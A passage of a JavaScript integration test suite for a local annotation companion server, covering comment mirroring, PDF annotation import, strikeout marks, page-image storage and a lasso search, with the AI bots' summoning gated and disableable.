    assert.equal(form.status, 415, 'a form post to a JSON-only route is refused');
    const ok = await FORM(base, '/reply', { url: PAGE1, thread_id: '__page__', text: 'from the reading room' });
    assert.equal(ok.status, 303, 'the reading room composer still posts its form');
  });

  await test('a multi-byte character split across body chunks arrives whole', async () => {
    const text = 'naïve café — 日本語 ✓ 🚂';
    const raw = Buffer.from(JSON.stringify({ url: PAGE1, thread_id: '__page__', text }), 'utf8');
    const cut = raw.indexOf(Buffer.from('🚂')) + 2; // inside the 4-byte emoji
    const r = await new Promise((resolve, reject) => {
      const rq = http.request(base + '/reply', { method: 'POST',
        headers: { 'content-type': 'application/json', 'content-length': raw.length } }, res => {
        let b = ''; res.on('data', c => { b += c; }); res.on('end', () => resolve({ status: res.statusCode, body: b }));
      });
      rq.on('error', reject);
      rq.write(raw.subarray(0, cut));
      setTimeout(() => { rq.write(raw.subarray(cut)); rq.end(); }, 60);
    });
    assert.equal(r.status, 200, r.body);
    const page = (await GET(base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.ok(page.page_chat.some(m => m.text === text), 'the text is stored exactly as sent');
  });

  // --- --no-agents ------------------------------------------------------
  await test('--no-agents persists the comment but refuses the summon', async () => {
    const offRoot = tmpRoot('noagents');
    const off = await startServer({ root: offRoot, args: ['--no-agents'] });
    const es = openEvents(off.base);
    await waitFor(() => es.events.some(e => e.type === 'hello'), 'sse hello (no-agents)');
    await POST(off.base, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });
    const r = await POST(off.base, '/thread', {
      url: PAGE1, quote: QUOTE1, prefix: '', suffix: '', msg: { text: '@claude thoughts?' },
    });
    assert.equal(r.json.ok, true);
    assert.equal(r.json.queued, false);
    assert.equal(r.json.reason, 'agents are off on this companion');
    const err = await waitFor(() => es.events.find(e => e.type === 'chat' && e.kind === 'error'), 'error event');
    assert.equal(err.url, PAGE1);
    assert.equal(err.target, r.json.thread.id);
    assert.match(err.error, /agents are off/);
    const health = await GET(off.base, '/health');
    assert.equal(health.json.bridge, 'disabled');
    const models = await GET(off.base, '/models');
    assert.deepEqual(models.json, { ok: true, current: null, options: null, status: null,
      effort: null, commands: null, verbosity: 'short', first_reply: 'alternate',
      keys: { claude: 'unset', codex: 'unset', modes: { claude: 'auto', codex: 'auto' } },
      bridge: 'disabled' });
    const effort = await POST(off.base, '/effort', { agent: 'claude', level: 'high' });
    assert.equal(effort.status, 409);
    const setModel = await POST(off.base, '/model', { agent: 'claude', model: 'claude-opus-5' });
    assert.equal(setModel.status, 409);
    assert.deepEqual(setModel.json, { ok: false, error: 'agents are off on this companion' });
    const relay = await POST(off.base, '/relay', { agent: 'both' });
    assert.equal(relay.status, 409);
    assert.deepEqual(relay.json, { ok: false, error: 'agents are off on this companion' });
    const page = (await GET(off.base, `/page?url=${encodeURIComponent(PAGE1)}`)).json;
    assert.equal(page.threads[0].msgs[0].text, '@claude thoughts?');
    es.close();
    off.proc.kill();
  });

  // --- the unified comment store ----------------------------------------
  // A visitor with no extension comments in a review page's OWN margin. Those
  // comments are projected into this record (POST /review-comments) so the
  // owner, the bots, send review and the export see one conversation rather
  // than two. The projection is a mirror and must therefore be idempotent:
  // the review server re-posts a page whenever anything on it changes.
  const REVIEW_URL = 'https://paper.example/01-introduction.html';
  const RC1 = 'user-01-introduction-blk-3-1756000000000';
  const RC2 = 'user-01-introduction-blk-9-1756000009999';
  const RC_BLOCK = 'user-01-introduction-doc-1756000005555';
  const rcPage = async () =>
    (await GET(base, `/page?url=${encodeURIComponent(REVIEW_URL)}`)).json;
  const mirror = (comments, extra = {}) =>
    POST(base, '/review-comments', { url: REVIEW_URL, title: 'Introduction', ...extra, comments });

  await test('a visitor\'s review-page comment lands as a Discuss thread, under their name', async () => {
    const r = await mirror([{
      id: RC1, author: 'mira', ts: '2026-08-20T09:00:00.000Z',
      quote: 'the sleeper network never really went away',
      prefix: 'In the last decade ', suffix: ' — the timetables say so',
      text: 'This overstates it. The Austrian service is the exception.',
    }]);
    assert.equal(r.status, 200);
    assert.equal(r.json.created, 1);
    const p = await rcPage();
    assert.equal(p.threads.length, 1);
    const t = p.threads[0];
    assert.equal(t.quote, 'the sleeper network never really went away');
    assert.equal(t.prefix, 'In the last decade ');
    assert.equal(t.suffix, ' — the timetables say so');
    assert.deepEqual(t.origin, { system: 'review', id: RC1 },
      'filed under the address it came from — that is what makes the mirror idempotent');
    assert.equal(t.msgs.length, 1);
    assert.equal(t.msgs[0].author, 'mira', 'authorship survives the crossing');
    assert.equal(t.msgs[0].ts, '2026-08-20T09:00:00.000Z',
      '…and so does the moment it was written, not the moment we heard about it');
    assert.equal(r.json.threads[RC1], t.id, 'the mirror is told where its comment went');
  });

  await test('mirroring the same comment again is not a second comment', async () => {
    const again = await mirror([{
      id: RC1, author: 'mira', ts: '2026-08-20T09:00:00.000Z',
      quote: 'the sleeper network never really went away',
      text: 'This overstates it. The Austrian service is the exception.',
    }]);
    assert.equal(again.json.created, 0);
    assert.equal(again.json.appended, 0);
    assert.equal((await rcPage()).threads.length, 1, 'one comment, one thread, however often it is mirrored');
  });

  await test('a reply left over there lands here once, and marks the thread as theirs again', async () => {
    const withReply = c => mirror([{ ...c, replies: [
      { author: 'mira', ts: '2026-08-20T10:15:00.000Z', text: 'Checked the timetable — I still think so.' },
    ] }]);
    const c = { id: RC1, author: 'mira', ts: '2026-08-20T09:00:00.000Z',
      quote: 'the sleeper network never really went away',
      text: 'This overstates it. The Austrian service is the exception.' };
    const first = await withReply(c);
    assert.equal(first.json.appended, 1);
    const second = await withReply(c);
    assert.equal(second.json.appended, 0, 'a reply is its author and its timestamp: it lands once');
    const t = (await rcPage()).threads[0];
    assert.equal(t.msgs.length, 2);
    assert.equal(t.msgs[1].text, 'Checked the timetable — I still think so.');
    assert.deepEqual(t.msgs[1].origin, { system: 'review', id: RC1 },
      'marked as mirrored, which is what stops the read-back sending it home again');
  });

  await test('a comment on the document as a whole goes to page chat, not onto an anchor', async () => {
    const r = await mirror([{
      id: RC_BLOCK, author: 'devraj', ts: '2026-08-20T11:00:00.000Z',
      quote: '', text: 'Reads well overall. The structure is the thing I would change.',
    }]);
    assert.equal(r.json.created, 1);
    assert.equal(r.json.threads[RC_BLOCK], '__page__');
    const p = await rcPage();
    assert.equal(p.threads.length, 1, 'no anchorless thread was minted — that would only be an orphan');
    const m = p.page_chat[p.page_chat.length - 1];
    assert.equal(m.author, 'devraj');
    assert.deepEqual(m.origin, { system: 'review', id: RC_BLOCK });
    const again = await mirror([{ id: RC_BLOCK, author: 'devraj', quote: '', text: 'Reads well overall.' }]);
    assert.equal(again.json.created, 0, '…and it too lands only once');
  });

  await test('filing over there files here; reopening HERE is never undone by the mirror', async () => {
    const c = { id: RC2, author: 'sam-w', ts: '2026-08-20T12:00:00.000Z',
      quote: 'the timetables say so', text: 'Source for this?' };
    await mirror([c]);
    const id = (await rcPage()).threads.find(t => t.origin.id === RC2).id;
    await mirror([{ ...c, resolved: true }]);
    assert.equal((await rcPage()).threads.find(t => t.origin.id === RC2).status, 'resolved');
    // the reader disagrees, here, with a click
    await POST(base, '/resolve', { url: REVIEW_URL, thread_id: id, resolved: false });
    await mirror([{ ...c, resolved: true }]);
    assert.notEqual((await rcPage()).threads.find(t => t.origin.id === RC2).status, 'resolved',
      'resolving travels one way: a stale review record must not close a thread the reader reopened');
  });

  await test('the projection summons only when it is asked to, and the mention is what summons', async () => {
    const quiet = await mirror([{
      id: 'user-quiet-1', author: 'mira', quote: 'a quiet claim',
      text: '@claude is this right?',
    }]);
    assert.equal(quiet.json.created, 1);
    assert.deepEqual(quiet.json.refusals, []);
    const noted = await mirror([{
      id: 'user-noted-1', author: 'mira', quote: 'a note to nobody',
      text: 'just parking a thought here', summon: true,
    }], { summon: true });
    assert.equal(noted.json.created, 1);
    const asked = await mirror([{
      id: 'user-asked-1', author: 'mira', quote: 'the second half',
      text: '@claude what is the source?',
    }], { summon: true });
    assert.equal(asked.json.created, 1);
    const t = await waitFor(async () => {
      const p = await rcPage();
      const hit = p.threads.find(x => x.origin && x.origin.id === 'user-asked-1');
      return hit && hit.msgs.length > 1 ? hit : null;
    }, 'the bot to answer the mirrored mention');
    assert.match(String(t.msgs[t.msgs.length - 1].author), /^claude/);
    const p = await rcPage();
    assert.equal(p.threads.find(x => x.origin.id === 'user-quiet-1').msgs.length, 1,
      'a paper that runs its own bridge answers there; summoning here too would say one thing twice');
    assert.equal(p.threads.find(x => x.origin.id === 'user-noted-1').msgs.length, 1,
      'and a note that tags nobody summons nobody, exactly as it does in the drawer');
  });

  await test('a mirrored comment is an ordinary thread everywhere else', async () => {
    const t = (await rcPage()).threads[0];
    // it replies, resolves and exports like any other — nothing downstream
    // asks whether a thread was written here or projected into here
    const reply = await POST(base, '/reply', { url: REVIEW_URL, thread_id: t.id, text: 'Fair. Softening it.' });
    assert.equal(reply.status, 200);
    const after = (await rcPage()).threads[0];
    assert.equal(after.msgs[after.msgs.length - 1].text, 'Fair. Softening it.');
    assert.equal(after.msgs[after.msgs.length - 1].origin, undefined,
      'a reply written HERE carries no origin — that is how the read-back knows to send it over');
  });

  await test('a projection with nothing usable in it changes nothing', async () => {
    const before = (await rcPage()).threads.length;
    const junk = await mirror([
      { id: '', author: 'mira', quote: 'x', text: 'no id' },
      { id: 'user-x', author: '', quote: 'x', text: 'no author' },
      { id: 'user-y', author: 'mira', quote: 'x', text: '   ' },
      { id: 'user-z', author: 'mira', quote: 'x', text: 'ok', origin: { system: 'invented' } },
    ]);
    assert.equal(junk.json.skipped, 3);
    assert.equal((await rcPage()).threads.length, before + 1, 'only the well-formed one was filed');
    assert.equal((await POST(base, '/review-comments', { url: REVIEW_URL, comments: [] })).status, 400);
    assert.equal((await POST(base, '/review-comments', { comments: [{ id: 'a' }] })).status, 400);
  });

  // --- the comments the PDF arrived with ---------------------------------
  // Same store, other system. The viewer reads a manuscript's Acrobat
  // highlights and Preview notes and offers them; accepting posts them here.
  // Everything that makes it safe to press twice is `origin`, exactly as it is
  // for the review mirror — so that is what these drive.
  const PDF_URL = 'bfp-pdf://text/' + 'c'.repeat(64);
  const A1 = '9f2b1c4d5e6f7a8b';
  const A2 = '1a2b3c4d5e6f7081';
  const A3 = 'ffeeddccbbaa9988';
  const pdfPage = async () =>
    (await GET(base, `/page?url=${encodeURIComponent(PDF_URL)}`)).json;
  const importAnnots = (annots, extra = {}) =>
    POST(base, '/pdf-annotations', { url: PDF_URL, title: 'adriana manuscript v4',
      site: 'local pdf', kind: 'pdf', file_name: 'adriana-manuscript-v4.pdf', ...extra, annots });

  await test('an Acrobat highlight becomes a thread, in the name of whoever wrote it', async () => {
    const r = await importAnnots([{
      id: A1, page: 3, author: 'adril', ts: '2026-08-20T18:06:06.000Z',
      quote: 'deploy and commit', prefix: 'the spacecraft will ', suffix: ' to the target',
      text: 'I agree that “deploy and commit” sounded very LLM-like.',
      kind: 'Highlight',
    }]);
    assert.equal(r.status, 200);
    assert.equal(r.json.created, 1);
    const p = await pdfPage();
    assert.equal(p.threads.length, 1);
    const t = p.threads[0];
    assert.equal(t.quote, 'deploy and commit');
    assert.equal(t.prefix, 'the spacecraft will ');
    assert.equal(t.page, 3, 'the page of the document, which is half of what a PDF quote means');
    assert.deepEqual(t.origin, { system: 'pdf-annot', id: A1 });
    assert.equal(t.msgs[0].author, 'adril', 'the annotation’s /T is the author');
    assert.equal(t.msgs[0].ts, '2026-08-20T18:06:06.000Z', '…and its /M is the moment');
    assert.equal(r.json.threads[A1], t.id);
    assert.equal(p.file_name, 'adriana-manuscript-v4.pdf', 'the record is made if it did not exist');
  });

  await test('re-opening the PDF offers nothing: the same annotation is the same thread', async () => {
    const again = await importAnnots([{
      id: A1, page: 3, author: 'adril', ts: '2026-08-20T18:06:06.000Z',
      quote: 'deploy and commit', text: 'I agree that “deploy and commit” sounded very LLM-like.',
    }]);
    assert.equal(again.json.created, 0);
    assert.equal((await pdfPage()).threads.length, 1);
  });

  await test('Acrobat’s own reply chain lands under its parent, once', async () => {
    const withReply = () => importAnnots([{
      id: A1, page: 3, author: 'adril', ts: '2026-08-20T18:06:06.000Z',
      quote: 'deploy and commit', text: 'I agree that “deploy and commit” sounded very LLM-like.',
      replies: [{ id: A2, author: 'angadh', ts: '2026-08-21T09:00:00.000Z', text: 'Renamed it.' }],
    }]);
    assert.equal((await withReply()).json.appended, 1);
    assert.equal((await withReply()).json.appended, 0, 'a reply carries its own id, and lands once');
    const t = (await pdfPage()).threads[0];
    assert.equal(t.msgs.length, 2);
    assert.equal(t.msgs[1].author, 'angadh');
    assert.deepEqual(t.msgs[1].origin, { system: 'pdf-annot', id: A2 });
  });

  await test('an edited annotation is a NEW comment, and the old thread stands', async () => {
    // the id is a hash of what the comment IS (annots.js), so editing it in
    // Acrobat makes a different one. The thread already here may hold a bot's
    // answer by now, and that answer does not belong to the edited sentence.
    const r = await importAnnots([{
      id: A3, page: 3, author: 'adril', ts: '2026-08-22T18:06:06.000Z',
      quote: 'deploy and commit', text: 'On reflection: “deploy and secure”.',
    }]);
    assert.equal(r.json.created, 1);
    const p = await pdfPage();
    assert.equal(p.threads.length, 2, 'two comments, because two things were said');
    assert.equal(p.threads[0].msgs.length, 2, 'and the first one is untouched');
  });

  await test('a sticky note with nothing near it goes to page chat, not to an orphan', async () => {
    const r = await importAnnots([{
      id: 'aaaabbbbccccdddd', page: 18, author: 'adril', ts: '2026-08-20T19:11:32.000Z',
      quote: '', text: 'The whole appendix needs renumbering.',
    }]);
    assert.equal(r.json.created, 1);
    const p = await pdfPage();
    const m = p.page_chat[p.page_chat.length - 1];
    assert.equal(m.text, 'The whole appendix needs renumbering.');
    assert.deepEqual(m.origin, { system: 'pdf-annot', id: 'aaaabbbbccccdddd' });
    assert.equal((await importAnnots([{ id: 'aaaabbbbccccdddd', page: 18, author: 'adril',
      quote: '', text: 'The whole appendix needs renumbering.' }])).json.created, 0,
    'and it too lands once');
  });

  await test('an imported thread is an ORDINARY thread everywhere else', async () => {
    const t = (await pdfPage()).threads[0];
    const reply = await POST(base, '/reply', { url: PDF_URL, thread_id: t.id, text: 'Fixed in v5.' });
    assert.equal(reply.status, 200);
    const after = (await pdfPage()).threads[0];
    const last = after.msgs[after.msgs.length - 1];
    assert.equal(last.text, 'Fixed in v5.');
    assert.equal(last.origin, undefined,
      'a reply written HERE carries no origin — it is not in the file, and the export knows it');
    const res = await POST(base, '/resolve', { url: PDF_URL, thread_id: t.id, resolved: true });
    assert.equal(res.status, 200);
  });

  await test('nothing summons a bot: an imported comment is somebody else’s remark', async () => {
    const before = (await pdfPage()).session_id;
    const r = await importAnnots([{
      id: '0011223344556677', page: 4, author: 'adril', ts: '2026-08-20T18:06:06.000Z',
      quote: 'the tumbling target', text: '@claude is this rate plausible?',
    }]);
    assert.equal(r.json.created, 1);
    assert.equal((await pdfPage()).session_id, before,
      'an @-mention inside somebody else’s annotation does not spend a turn on import');
  });

  // --- the mark: what was DONE to the passage ---------------------------
  // Adobe's two tools. A highlight says "look at this"; a strikeout says "this
  // should go". The file already knows which — /StrikeOut and /Squiggly are
  // deletions — and Discuss keeps the distinction rather than flattening every
  // markup into one yellow thread.
  await test('a StrikeOut in the file comes in struck', async () => {
    const r = await importAnnots([{
      id: 'abcd0000abcd0001', page: 5, author: 'adril', ts: '2026-08-20T18:06:06.000Z',
      quote: 'Nobody at the club disputed it', text: 'Cut this — it is not supported.',
      kind: 'StrikeOut',
    }]);
    assert.equal(r.json.created, 1);
    const t = (await pdfPage()).threads.find(x => x.origin && x.origin.id === 'abcd0000abcd0001');
    assert.equal(t.mark, 'strike');
  });

  await test('…and a Squiggly, which means the same thing to whoever drew it', async () => {
    await importAnnots([{ id: 'abcd0000abcd0002', page: 5, author: 'adril',
      quote: 'one week at a time', text: 'garbled', kind: 'Squiggly' }]);
    const t = (await pdfPage()).threads.find(x => x.origin && x.origin.id === 'abcd0000abcd0002');
    assert.equal(t.mark, 'strike');
  });

  await test('a Highlight and an Underline stay highlights, and carry no mark at all', async () => {
    await importAnnots([{ id: 'abcd0000abcd0003', page: 5, author: 'adril',
      quote: 'structural failure of oversight', text: 'look at this', kind: 'Underline' }]);
    const p = await pdfPage();
    const t = p.threads.find(x => x.origin && x.origin.id === 'abcd0000abcd0003');
    assert.equal(t.mark, undefined, 'nothing is written for the default — nothing to migrate');
    const first = p.threads.find(x => x.origin && x.origin.id === A1);
    assert.equal(first.mark, undefined, 'and the Highlight imported before any of this existed still reads back');
  });

  await test('a thread struck by hand is struck in the record', async () => {
    const r = await POST(base, '/thread', { url: PDF_URL, quote: 'the tumbling target',
      prefix: '', suffix: '', mark: 'strike', msg: { text: 'This sentence should come out.' } });
    assert.equal(r.status, 200);
    assert.equal(r.json.thread.mark, 'strike');
    const t = (await pdfPage()).threads.find(x => x.id === r.json.thread.id);
    assert.equal(t.mark, 'strike');
  });

  await test('a strikeout needs no words: the line through the passage IS the message', async () => {
    const r = await POST(base, '/thread', { url: PDF_URL, quote: 'kept doing what they had been doing',
      mark: 'strike', msg: { text: '' } });
    assert.equal(r.status, 200);
    assert.equal(r.json.thread.mark, 'strike');
    assert.equal(r.json.thread.msgs[0].text, '');
    assert.equal(r.json.thread.msgs[0].author, 'angadh', 'and it is still signed');
  });

  await test('…while an empty HIGHLIGHT still says nothing and is still refused', async () => {
    assert.equal((await POST(base, '/thread',
      { url: PDF_URL, quote: 'the tumbling target', msg: { text: '   ' } })).status, 400);
    assert.equal((await POST(base, '/thread',
      { url: PDF_URL, quote: 'the tumbling target', mark: 'highlight', msg: { text: '' } })).status, 400);
  });

  await test('an unknown mark is a highlight, not an error', async () => {
    const r = await POST(base, '/thread', { url: PDF_URL, quote: 'a rate plausible enough',
      mark: 'wavy', msg: { text: 'ordinary comment' } });
    assert.equal(r.status, 200);
    assert.equal(r.json.thread.mark, undefined);
  });

  await test('striking a passage you had already highlighted is a second, different comment', async () => {
    const body = { url: PDF_URL, quote: 'the same passage twice', msg: { text: 'same words' } };
    const a = await POST(base, '/thread', body);
    const b = await POST(base, '/thread', body);
    assert.equal(b.json.deduped, true, 'same act, seconds apart, is one comment');
    const c = await POST(base, '/thread', { ...body, mark: 'strike' });
    assert.ok(!c.json.deduped, 'but striking it is not the same act');
    assert.notEqual(c.json.thread.id, a.json.thread.id);
    assert.equal(c.json.thread.mark, 'strike');
  });

  await test('a malformed annotation is skipped, not half-filed', async () => {
    const before = (await pdfPage()).threads.length;
    const junk = await importAnnots([
      { id: '', page: 1, author: 'adril', quote: 'x', text: 'no id' },
      { id: '!!!!', page: 1, author: 'adril', quote: 'x', text: 'an id of nothing but punctuation' },
      { id: '9999888877776666', page: 1, author: 'adril', quote: 'x', text: '   ' },
      { id: '5555444433332222', page: 1, author: 'adril', quote: 'x', text: 'this one is fine' },
    ]);
    assert.equal(junk.json.created, 1);
    assert.equal(junk.json.skipped, 3);
    assert.equal((await pdfPage()).threads.length, before + 1);
    assert.equal((await POST(base, '/pdf-annotations', { url: PDF_URL, annots: [] })).status, 400);
    assert.equal((await POST(base, '/pdf-annotations', { annots: [{ id: A1 }] })).status, 400);
  });

  // --- the picture of a page: the half of a document that is not text -----
  // A figure is in no extract. The viewer renders the page and posts it here;
  // the turn names the file and the CLI opens it. What is driven: the door
  // (owner-only, capped, an image and not merely a name ending in .png), the
  // content key (a re-capture writes nothing), and the three states the
  // envelope can be in — the picture is there, it could have been there and is
  // not, or this turn is about no page at all.
  const IMG_URL = 'bfp-pdf://text/' + 'd'.repeat(64);
  const IMG_KEY = crypto.createHash('sha1').update(IMG_URL).digest('hex');
  const SNAP_DIR = path.join(root, '.botference', 'plugin', 'snapshots');
  const PNG_RED = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAADElEQVR4nGP4z8AAAAMBAQDJ/pLvAAAAAElFTkSuQmCC';
  const PNG_BLUE = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAADElEQVR4nGNgYPgPAAEDAQAIicLsAAAAAElFTkSuQmCC';
  const imgFile = n => path.join(SNAP_DIR, `${IMG_KEY}-p${n}.png`);

  await test('a rendered page is stored beside the snapshot, and a re-capture writes nothing', async () => {
    await POST(base, '/page', { url: IMG_URL, title: 'A Paper With Figures', site: 'local pdf', kind: 'pdf' });
    const first = await POST(base, '/page-image', { url: IMG_URL, page: 4, data: PNG_RED });
    assert.equal(first.status, 200);
    assert.equal(first.json.stored, true);
    assert.equal(first.json.path, imgFile(4), 'named by page, beside the snapshot');
    assert.ok(fs.existsSync(imgFile(4)), 'the picture really is on disk');
    assert.equal(fs.readFileSync(imgFile(4)).slice(1, 4).toString(), 'PNG', 'and it is a PNG');
    const mtime = fs.statSync(imgFile(4)).mtimeMs;
    const again = await POST(base, '/page-image', { url: IMG_URL, page: 4, data: PNG_RED });
    assert.equal(again.json.stored, false, 'the same page rendered again is a no-op');
    assert.equal(again.json.unchanged, true);
    assert.equal(fs.statSync(imgFile(4)).mtimeMs, mtime, 'the file was not rewritten');
    // …but a page that CHANGED is replaced: this is a cache of the document as
    // it is now, exactly as a snapshot is
    const moved = await POST(base, '/page-image', { url: IMG_URL, page: 4, data: PNG_BLUE });
    assert.equal(moved.json.stored, true);
    assert.equal(fs.readFileSync(imgFile(4)).toString('base64'), PNG_BLUE);
    // a data: url, which is what canvas.toDataURL hands the extension
    const asDataUrl = await POST(base, '/page-image',
      { url: IMG_URL, page: 5, data: `data:image/png;base64,${PNG_RED}` });
    assert.equal(asDataUrl.json.stored, true);
    assert.ok(fs.existsSync(imgFile(5)));
  });

  await test('the door refuses a non-image, an oversized page, an unknown page and a guest', async () => {
    const notAnImage = await POST(base, '/page-image',
      { url: IMG_URL, page: 6, data: Buffer.from('<html>not a figure</html>').toString('base64') });
    assert.equal(notAnImage.status, 400);
    assert.deepEqual(notAnImage.json, { ok: false, error: 'not a PNG or JPEG' });
    const huge = await POST(base, '/page-image',
      { url: IMG_URL, page: 6, data: Buffer.alloc(5 * 1024 * 1024).toString('base64') });
    assert.equal(huge.status, 200);
    assert.equal(huge.json.stored, false);
    assert.equal(huge.json.reason, 'page image too large');
    assert.ok(!fs.existsSync(imgFile(6)), 'nothing refused ever lands on disk');
    assert.equal((await POST(base, '/page-image', { url: IMG_URL, data: PNG_RED })).status, 400);
    assert.equal((await POST(base, '/page-image', { url: IMG_URL, page: 0, data: PNG_RED })).status, 400);
    assert.equal((await POST(base, '/page-image', { url: IMG_URL, page: 2, data: '' })).status, 400);
    assert.equal((await POST(base, '/page-image',
      { url: 'https://nowhere.test/none', page: 1, data: PNG_RED })).status, 404);
  });

  await test('a turn on a captured page names the image; one on an uncaptured page says so', async () => {
    // page 4 has a picture (above); page 9 has none
    const from = inputs(logFile).length;
    const seen = await POST(base, '/thread', {
      url: IMG_URL, quote: 'Figure 3: drift by cohort', prefix: '', suffix: '', page: 4,
      msg: { text: '@claude what does this plot actually show?' },
    });
    assert.equal(seen.json.queued, true);
    const turn = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the turn');
    assert.ok(turn.includes(`A rendered image of page 4 of this document is on this machine, at ${imgFile(4)}`),
      'the image is named by absolute path');
    assert.ok(turn.includes('claude: the Read tool; codex: view_image'),
      'and each bot is told the verb its own CLI has');
    assert.ok(turn.includes('never infer'), 'with the instruction not to answer from the caption');

    const from2 = inputs(logFile).length;
    await POST(base, '/thread', {
      url: IMG_URL, quote: 'Figure 9: the apparatus', prefix: '', suffix: '', page: 9,
      msg: { text: '@claude and this one?' },
    });
    const blind = await waitFor(() => inputs(logFile).slice(from2).find(t => t.startsWith('@claude ')), 'the blind turn');
    assert.ok(blind.includes('No rendered image of page 9 is available'),
      'a page that was never captured is said out loud, not passed over in silence');
    assert.ok(blind.includes('say plainly that you cannot see it'));
    assert.ok(!blind.includes(imgFile(4)), 'and no other page\'s picture is offered in its place');
  });

  await test('page chat on a document with pictures is told which pages have them', async () => {
    const from = inputs(logFile).length;
    await POST(base, '/reply', { url: IMG_URL, thread_id: '__page__', text: '@claude what is in figure 3?' });
    const turn = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the page-chat turn');
    assert.ok(turn.includes('Rendered images of some of this document\'s pages'), 'the list rides page chat');
    assert.ok(turn.includes(`page 4: ${imgFile(4)}`) && turn.includes(`page 5: ${imgFile(5)}`),
      'naming every page that has one');
    assert.ok(!turn.includes('No rendered image of page'), 'page chat sits on no page, so nothing is missing');
  });

  await test('an ARTICLE says nothing about figures either way', async () => {
    const url = 'https://ledger.test/2026/plain-article';
    await POST(base, '/page', { url, title: 'A Plain Article', site: 'ledger.test' });
    const from = inputs(logFile).length;
    await POST(base, '/thread', { url, quote: 'a plain passage', prefix: '', suffix: '', page: 2,
      msg: { text: '@claude a plain question' } });
    const turn = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the article turn');
    assert.ok(!turn.includes('rendered image'), 'no page-vision line on a page that is not a document');
    assert.ok(!turn.includes('No rendered image'), 'and no apology for one either');
  });

  await test('deleting the page takes its pictures with it', async () => {
    assert.ok(fs.existsSync(imgFile(4)) && fs.existsSync(imgFile(5)));
    const r = await POST(base, '/delete-page', { url: IMG_URL });
    assert.equal(r.status, 200);
    assert.ok(!fs.existsSync(imgFile(4)) && !fs.existsSync(imgFile(5)),
      'a picture of a page of a deleted document is nobody\'s');
  });

  // --- real config, no mock: the bridge must stay lazy ------------------
  await test('a server with the real bridge config serves /health and /test-page without spawning it', async () => {
    const realRoot = tmpRoot('real');
    const real = await startServer({ root: realRoot });
    const health = await GET(real.base, '/health');
    assert.deepEqual(health.json, { ok: true, capabilities: { draft_blog: 1 }, bridge: 'stopped', queue: 0, queues: [], hub_follows: 0,
      bridges: { live: 1, max: 1, workspace: 0, blog: 0 } });
    // a relay with nothing running must refuse rather than spawn the bridge
    const relay = await POST(real.base, '/relay', { agent: 'claude' });
    assert.equal(relay.status, 409);
    assert.deepEqual(relay.json, { ok: false, error: 'agents are idle — nothing to relay' });
    assert.equal((await GET(real.base, '/health')).json.bridge, 'stopped', 'still no bridge');
    const page = await GET(real.base, '/test-page');
    assert.equal(page.status, 200);
    assert.ok(page.body.includes('<h1>The Quiet Return of the Night Train</h1>'));
    assert.ok(page.body.includes('og:title'));
    assert.ok(fs.existsSync(path.join(realRoot, '.botference', 'plugin', 'config.json')),
      'config.json is created with defaults on first run');
    assert.ok(!/bridge/i.test(real.out().replace(/[^\n]*companion live[^\n]*/g, '')), 'no bridge chatter');
    real.proc.kill();
  });

  // --- lasso: search, attach, detach, and what the turn then says --------
  //
  // The MODULE is lasso.test.mjs's. What is here is the three doors and the
  // one thing only a real server and a real bridge can show: that an attached
  // digest reaches the bots as a PATH on every turn, and that they are told to
  // read it rather than being handed its contents.
  {
    const lRoot = tmpRoot('lasso');
    const lLog = path.join(lRoot, 'bridge-log.jsonl');
    const lVault = tmpRoot('lasso-vault');
    const lDir = path.join(lRoot, '.botference', 'plugin');
    fs.mkdirSync(lDir, { recursive: true });

    // a council of the reader's own, vouched for, with one chat in it
    const cRoot = tmpRoot('lasso-council');
    fs.writeFileSync(path.join(cRoot, 'project.json'), JSON.stringify({ version: 1 }));
    fs.mkdirSync(path.join(cRoot, 'work', 'sessions'), { recursive: true });
    fs.mkdirSync(path.join(cRoot, 'projects'), { recursive: true });
    fs.writeFileSync(path.join(cRoot, 'projects', 'portfolio.json'), JSON.stringify({
      version: 1, projects: [{ id: 'sleepers', title: 'Sleeper economics', status: 'active' }] }));
    fs.writeFileSync(path.join(cRoot, 'work', 'sessions', 'sess-load.json'), JSON.stringify({
      version: '2', session_id: 'sess-load', project_id: 'sleepers',
      title: 'Load factors on the Vienna run', updated_at: '2026-08-20T10:00:00Z',
      transcript: [
        { speaker: 'user', text: 'what load factor do the sleepers actually run at?' },
        { speaker: 'claude', text: 'Sixty-one per cent across the Vienna run, and the math only works above seventy.' },
      ] }));

    // …and a folder of their own, with a paper in it
    const lFolder = tmpRoot('lasso-folder');
    fs.writeFileSync(path.join(lFolder, 'sleeper-economics.md'),
      '# Sleeper economics\n\nWhat a night train costs to run per berth.\n');
    fs.writeFileSync(path.join(lFolder, 'unrelated.txt'), 'a shopping list');

    fs.writeFileSync(path.join(lDir, 'config.json'), JSON.stringify({
      vault_path: lVault, export_folder: 'Web Clippings', author: 'angadh',
      // the REAL path: the companion keys its roots map by the resolved
      // one (workspace.realish), and on macOS a temp dir is a symlink
      council_roots: { [fs.realpathSync(cRoot)]: true }, lasso_folders: [lFolder],
    }, null, 2));

    // the far end of a "web" link is a loopback server, which the companion
    // will never fetch; test/fake-web.mjs gives it a pretend public name
    const FAKE_WEB_PORT_FILE = path.join(lRoot, 'fake-web-port');
    const l = await startServer({
      root: lRoot,
      env: {
        PLUGIN_BRIDGE_CMD: JSON.stringify([process.execPath, MOCK]),
        MOCK_BRIDGE_LOG: lLog, MOCK_TURN_DELAY_MS: '150',
        PLUGIN_SID_WAIT_MS: '600',
        NODE_OPTIONS: `${process.env.NODE_OPTIONS || ''} --import ${JSON.stringify(path.join(TEST, 'fake-web.mjs'))}`.trim(),
        FAKE_WEB_PORT_FILE,
      },
    });
    const lb = l.base;
    await POST(lb, '/page', { url: PAGE1, title: TITLE1, site: 'ledger.test' });

    await test('GET /lasso searches the reader\'s pages, chats and folders', async () => {
      const r = await GET(lb, '/lasso?q=' + encodeURIComponent('sleeper') + '&url=' + encodeURIComponent(PAGE1));
      assert.equal(r.status, 200);
      const kinds = r.json.results.map(x => x.kind);
      assert.ok(kinds.includes('file'), 'the paper in the watched folder');
      const file = r.json.results.find(x => x.kind === 'file');
      assert.equal(file.title, 'sleeper-economics.md');
